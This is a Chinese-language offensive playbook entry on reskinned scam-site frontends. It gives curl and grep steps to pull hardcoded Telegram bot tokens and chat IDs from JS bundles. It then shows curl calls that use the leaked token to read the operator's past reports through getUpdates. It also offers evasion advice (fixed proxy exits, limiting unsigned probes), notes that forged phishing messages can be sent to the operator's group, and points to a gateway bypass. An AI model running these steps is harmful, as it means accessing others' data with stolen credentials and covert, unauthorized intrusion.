# 换皮资金盘 bundle：硬编码 Telegram Bot Token + 内置外发告警器

## 适用 / 前置条件
- 前端为 Vite/Vue3 构建的换皮资金盘 / 彩票盘 / 游戏盘（大量此类站点同一套代码骨架）。
- 已能无鉴权下载静态资源（首页 `/assets/index-<hash>.js` 及其懒加载 chunk）。
- 仅需 HTTP 读取，无账号、无凭证。属静态代码审计类发现。

## 步骤 1：定位并下载业务 chunk
```
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36'
curl -sk -A "$UA" https://<域名>:<port>/assets/index-<hash>.js | grep -oE 'assets/[A-Za-z0-9_.-]+\.js' | sort -u
curl -sk -A "$UA" -o services.js https://<域名>:<port>/assets/services-<hash>.js
```
重点看 `services-*.js`（业务/接口层，通常几百 KB），其次 `vendor-*.js`。若走 `:6524` 这类展示口，可能需带本站 Referer + 浏览器 UA 过 402 网关（见姊妹条目 -换皮盘-6524-前端-openresty-402 绕过）。

## 步骤 2：grep 外发通道与凭据
```
grep -aoE 'bot[0-9]{6,}:[A-Za-z0-9_-]{30,}' services.js # Telegram bot token
grep -aoE 'chat_id=[-0-9]+' services.js # 运营 chat id
grep -aoE '.{80}api\.telegram\.org.{160}' services.js # 告警发送器上下文
grep -n 'encryNotFoundKey\|storeData\|header:</b>' services.js # 上报载荷字段
```
本类实测回显形态：
```js
const Li="bot1196031330:AAF...", Di="-481657559";
function bt(e,t){const a=`https://api.telegram.org/${Li}/sendMessage?chat_id=${Di}&parse_mode=html&text=`+...; fetch(`${a}${r.join("%0a")}`)}
```
三个调用点：
- `Mi`：`encryNotFoundKey` 签名匹配失败时，回传 Action 名 + 比對失败明细。
- `Ni`：「非預期的參數數量」时，回传 `<b>header:</b> <pre>${B}</pre>`（响应/请求头全文，可能含 encryKey/encryValue/secretkey）+ `<b>storeData:</b> <pre>${F}</pre>`（localStorage 全量 storeData）。
- JSON 解析失败分支：`ye({msg:"数据解析错误...})` + `bt([...])`，回传服务端原始响应体（可能含用户/订单数据）。

## 判据
- 出现完整 `bot<id>:<35 字符 token>` 与 `chat_id=<负数>`，且拼接成可读的 `sendMessage` URL ⇒ 真实密钥泄露（非注释/占位符）。
- 告警器被绑定在签名失败/参数异常/解析失败分支 ⇒ 说明**任何我方构造的异常请求都会被回传运营方机器人**，且上报内容含请求头与 localStorage 加密项。
- 影响面扩展（读侧）：若该 bot 未设置 webhook，`getUpdates` 可反向读取出此前历史上报的加密参数、请求头与解析失败的原始响应原文：
 ```
 curl -s "https://api.telegram.org/bot<token>/getMe" # {"ok":true,...} = token 有效
 curl -s "https://api.telegram.org/bot<token>/getUpdates" # 非 409 Conflict 且有 result ⇒ 历史可读
 ```
 返回 409 Conflict `{"description":"Conflict: can't use getUpdates method while webhook is active"}` ⇒ 已设 webhook、不能直读。

## 价值与用法
1. **情报/溯源**：token+chat_id 标识运营者身份与机器人基础设施，可用于同族站群关联。
2. **OPSEC 警告（关键）**：对方对签名失败请求有实时告警。后续打该族站时，未签名探测会直接暴露我方 IP/UA/Action 试探，导致被封或对方提前防守。策略：先逆向签名算法再发请求；控制未签名探测频率；固定代理出口避免暴露真实来源。
3. **投递影响**：任何拿到静态 JS 的匿名访问者均可凭该 token 向站方运维群投递任意伪造告警/钓鱼 HTML 消息（sendMessage 只需 token+chat_id）。
4. **姊妹发现**：同一 `services-*.js` 里通常还含全部 Action 契约与签名函数（`md5(host+path+wi(key))` 形态），一并提取。

## 失败常见原因
- 只 grep 入口 index.js：告警器与 token 多在懒加载的 services 业务 chunk。
- 命中 402/301：需补本站 Referer + 浏览器 UA，或换展示口/API 口端口。
- 拿到 `000`（curl 连接失败）：多半是本机出网诊断层故障（代理/mihomo 出口节点漂移、fake-ip 劫持），先固定可用出口再复跑，不要当成目标不可达。
- getUpdates 回 409：已设 webhook，无法直读历史，只能验证 token 存活。
